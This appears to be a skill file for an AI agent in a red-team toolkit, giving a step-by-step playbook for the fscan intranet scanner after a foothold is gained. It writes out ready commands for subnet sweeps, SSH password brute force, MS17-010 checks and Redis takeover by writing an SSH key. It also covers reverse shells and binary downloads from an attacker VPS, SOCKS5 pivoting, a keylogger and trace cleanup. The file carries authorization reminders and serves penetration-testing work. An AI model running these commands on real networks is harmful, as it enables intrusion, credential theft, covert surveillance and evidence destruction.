---
name: fscan-intranet
description: "fscan v2.2.1 comprehensive intranet scanning: liveness probing, port/service identification, 28 categories of weak-password brute force, unauthenticated access and high-risk vulnerabilities (MS17-010/SMBGhost), Redis exploitation and SOCKS5 tunnelling"
whenToUse: After entering the intranet (jump host/WebShell/socks5 tunnel), quickly widen the asset surface, find weak passwords and unauthenticated access, and turn reachability into attackable points
role: internal
enabled: true
---

# fscan (comprehensive intranet scanning with weak passwords/vulnerabilities)

`fscan` = **breadth-first intranet census**: drop in a C-segment and within minutes it reports live hosts, open ports, service fingerprints, web titles,
weak passwords, unauthenticated access and high-risk vulnerabilities. **It is noisy**, so use it on intranets only (for internet-facing targets use the external scanning skills).

## Division of labour with gogo

| | fscan | gogo |
| --- | --- | --- |
| Purpose | Comprehensive census + brute force + exploitation | High-performance mapping + fingerprints + information extraction |
| Noise | High (600 threads by default + brute force + POC) | Controllable (`--opsec`, self-tuned threads/timeouts) |
| Which first | Clear target, need weak passwords and holes fast | Large segments, map the surface first, need fingerprints and titles |

**Recommended order**: first use `gogo` to map the surface and produce an asset list -> then use `fscan` for targeted brute force and vulnerability checks on confirmed live targets.

## Binaries

```
Local : $DSH_HOME/redteam/toolkit/fscan/fscan          (v2.2.1, with local plugins)
        $DSH_HOME/redteam/toolkit/fscan/fscan_windows_x64.exe
        $DSH_HOME/redteam/toolkit/fscan/fscan_linux_arm64
VPS   : http://<YOUR_VPS_IP>:9100/fscan                     (payload directory from skill vps-reverse-shell)
```

The install script only downloads the linux/amd64 `fscan`. The Windows and ARM files must be added by hand; on the current platform only the main file above is used.

**Transferring to the jump host/target** (intranet scanning must run where the intranet is reachable):

```bash
# Download directly on the jump host (start the payload service on the VPS: ~/.dsh/redteam/toolkit/vps/vps.sh serve 9100)
curl -o fscan http://<YOUR_VPS_IP>:9100/fscan && chmod +x fscan
# or upload it from this machine through shells
```

## Discipline (read this first)

1. **Scope**: only use segments from the authorized list; use `-eh/-ehf` to explicitly exclude the office network, printers, ICS and cloud metadata (169.254.169.254).
2. **Do not knock devices over**: the default `-t 600` is dangerous for old devices/ICS. Start with `-t 100 -time 3` on an intranet, and raise it only once the devices are confirmed to cope.
3. **No brute force first, then brute force**: round one with `-nobr -nopoc` maps the asset surface only; only after confirming the target's importance and authorization do you open up round two.
4. **Avoid honeypots/IDS**: rate-limit with `-rate` and cap packets with `-maxpkts`; an administrator may be watching.
5. **DNSLog exfiltration**: `-dns -domain <YOUR_DNSLOG_DOMAIN>`; do not send sensitive data through public DNSLog services.

## Standard operating procedure (SOP)

```bash
# 0) Confirm where you are and what you can reach
ip a; ip route

# 1) Liveness census (fastest; delineate the live hosts first)
./fscan -h 10.0.0.0/24 -m icmp -o alive.txt -nocolor

# 2) Asset surface (no brute force, no POC; quietest)
./fscan -h 10.0.0.0/24 -np -nobr -nopoc -t 100 -time 3 -o assets.txt

# 3) Web first: hand the web ports from assets.txt to the screenshot/fingerprint stage
./fscan -h 10.0.0.0/24 -p 80,443,8080,8000,8888,9000,7001,9090 -nobr -nopoc -nocolor

# 4) Targeted brute force (after authorization is confirmed)
./fscan -h 10.0.0.5 -m ssh -user root -pwdf /tmp/pass.txt -t 5

# 5) High-risk vulnerabilities and unauthenticated access
./fscan -h 10.0.0.0/24 -m ms17010,smbghost -nobr
./fscan -h 10.0.0.0/24 -p 6379,27017,9200,11211,2181 -nobr -nopoc
```

## Parameter cheat sheet (measured against v2.2.1 `-help`)

**Targets**
```
-h  <IP|CIDR|file|domain>   target (IP-range files work too)
-hf <file>                host file        -eh/-ehf  exclude hosts/exclude file
-u  <URL>  -uf <file>     single URL / URL file     -domain <domain>
```

**Ports and liveness**
```
-p  21,22,80,443,3306,6379,10000-10100    ports (about 150 common ports built in by default)
-pf <file>  port file        -ep exclude ports
-np         disable ping probing (scan ports only, faster)      -ao  liveness probing only
-nsp        disable segment pre-filtering (faster on large segments)          -ntp disable TCP supplementary probing
```

**Modes**
```
-m all        default full workflow (including brute force + POC)
-m icmp       liveness only
-m <plugin>   run only the specified service plugin, e.g. -m ssh / -m redis / -m smb2 / -m ms17-010 / -m netbios
-nobr         disable brute force   -nopoc disable POC   -noredis disable Redis exploitation
```

**Concurrency and throttling** (critical for OPSEC)
```
-t 600       port scanning threads        -time 3   port timeout (seconds)
-mt 20       module threads               -wt 5     web timeout
-gt 0        global timeout (seconds)     -retry 3  retry count
-rate 0      maximum packets per minute (0 = unlimited)   -maxpkts 0  total packet cap
-num 20      POC concurrency              -icmp-rate 0.1  ICMP rate
```

**Credentials (brute force)**
```
-user/-pwd      single username/password pair          -userf/-pwdf  dictionary files
-upf            username:password pair file            -usera/-pwda  append several (comma/space separated)
-hash/-hashf    NTLM hash spraying                     -sshkey       private key login
```

**Exploitation (use once obtained, mind the authorization boundary)**
```
-rf <pubkey>       Redis public-key write (write authorized_keys to get SSH)
-rs                Redis Shell        -rwc/-rwf/-rwp  Redis written content/file/path
-rsh <ip:port>     reverse shell to the given address (pairs with skill vps-reverse-shell)
-sc <shellcode>    MS17-010 ShellCode
-local <plugin>    local plugins: systeminfo / keylogger / cleaner etc. (run on the jump host)
-start-socks5 1080 start a SOCKS5 service on the jump host, exposing the intranet to this machine
-fsh-port 4444     forward shell service port
```

**Proxy (the core usage once a tunnel exists)**
```
-socks5 127.0.0.1:1080                 go through SOCKS5 (suo5 / ssh -D / frp all work)
-socks5 socks5://user:pass@127.0.0.1:1080
-proxy http://127.0.0.1:8080           go through an HTTP proxy
```

**Output**
```
-o result.txt    output file        -f txt|json|csv   format
-no              do not save results      -silent  silent     -nocolor/-nopg  disable colour/progress bar
-lang zh|en      language            -log "base,info,success"   log level
-dns             record DNS logs (pairs with -domain for exfiltration detection)
-perf            output performance statistics as JSON
```

## Key scenarios

### 1. Scanning an intranet through a tunnel (most common)

```bash
# Prerequisite: a SOCKS5 already exists (skill suo5-tunnel, or ssh -D from vps-reverse-shell)
# Measured: fscan -socks5 really does send traffic into the tunnel
./fscan -h 10.0.0.0/24 -p 22,80,445,3306,6379 -np -nobr -nopoc \
        -socks5 127.0.0.1:1080 -t 50 -time 5 -o intranet.txt
```

Note: do not open too many threads through a proxy (the tunnel itself is the bottleneck); around `-t 50` is enough.

### 2. Opening a tunnel on the jump host for local use

Run on the jump host (expose the intranet 10 segment on VPS port 9100, then forward it back locally over ssh):

```bash
./fscan -start-socks5 1080      # jump host:1080 becomes SOCKS5
# Reverse tunnel on the VPS: ssh -R 9200:127.0.0.1:1080 ubuntu@<YOUR_VPS_IP>
# Locally: ssh -L 1080:127.0.0.1:9200 ubuntu@<YOUR_VPS_IP>
# Afterwards every tool can use -socks5 127.0.0.1:1080
```

### 3. Grabbing privileges directly through Redis

```bash
./fscan -h 10.0.0.5 -p 6379 -m redis -rf ~/.ssh/id_rsa.pub     # write public key -> ssh in
./fscan -h 10.0.0.5 -p 6379 -rs                                  # Redis Shell
./fscan -h 10.0.0.5 -p 6379 -rsh <YOUR_VPS_IP>:9000              # reverse shell to the VPS listener
```

### 4. After landing on a server

```bash
./fscan -local systeminfo        # system information, environment variables, domain controller, network interfaces
./fscan -local keylogger         # keystroke logging (specify output with -keylog-output)
./fscan -local cleaner           # trace cleanup
```

## Persisting results (mandatory)

fscan's txt output is sectioned; parse it and insert every record:

```bash
# Every live host
redteam_asset_add  { engagement, ip, source: "fscan", tags: ["internal"] }
# Every open port/service
redteam_asset_add  { engagement, ip, port, service, banner }   # or link with asset_link
# Credentials and access from brute force/unauthenticated access
redteam_credential_add { engagement, host, username, secret_type, secret_ref: "runs/fscan-<segment>.txt" }
redteam_access_add     { engagement, host, username, method: "ssh", privilege, session_ref }
# Confirmed vulnerabilities (must come with http_evidence or equivalent proof)
redteam_vuln_add   { engagement, target, name: "Redis unauthenticated access", severity: "high", evidence_ref }
```

**Discipline**: the file produced by `-o` is evidence; copy it back into `runs/`. Do not treat a glance at the terminal as a record.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Cannot scan / extremely slow | Drop `-np`, lower `-t`, raise `-time`; on large segments run `-m icmp` first to delineate live hosts |
| Everything looks falsely open | A firewall/load balancer in between answers SYN-ACK; raise `-time` and re-check with `-retry` |
| ICMP fails | Requires root/`CAP_NET_RAW`; use `sudo ./fscan -m icmp`, or switch to `-np` and scan ports only |
| Brute force locks accounts | Start with a small `-usera` test and confirm there is no lockout policy (domain accounts are especially risky) |
| Chinese text garbled | `-lang en` or `export LANG=zh_CN.UTF-8` |
| Need it quieter | `-nobr -nopoc -nocolor -nopg -t 50 -rate 6000`, plus `-silent` if necessary |

## Related skills

- `gogo-intranet`: map the surface with it first
- `suo5-tunnel`: WebShell -> SOCKS5, giving fscan its `-socks5` entry
- `vps-reverse-shell`: the landing end for `-rsh`, and payload delivery
- `webshell-toolkit`: managing a WebShell once obtained
